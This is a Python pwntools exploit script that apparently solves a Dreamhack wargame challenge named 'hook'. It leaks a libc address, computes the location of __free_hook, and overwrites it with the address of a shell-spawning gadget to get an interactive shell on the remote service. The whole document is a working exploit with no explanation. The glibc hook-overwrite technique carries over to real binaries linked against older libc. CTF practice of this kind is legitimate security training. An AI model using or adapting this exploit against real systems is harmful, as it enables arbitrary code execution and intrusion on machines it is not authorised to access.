from pwn import *

p = remote("host3.dreamhack.games",15776)

e = ELF("./hook", checksec = False)
libc = ELF("./libc-2.23.so", checksec = False)

p.recvuntil("stdout: ")
stdout_addr = int(p.recvline()[:-1],16)

stdout_offset = libc.symbols["_IO_2_1_stdout_"]
libc_base = stdout_addr - stdout_offset
hook_offset = libc.symbols["__free_hook"]
hook_addr = libc_base + hook_offset

system = 0x400a11

p.sendlineafter("Size: ", b"40")


payload = p64(hook_addr) + p64(system) 

p.sendafter("Data: ",payload)

p.interactive()

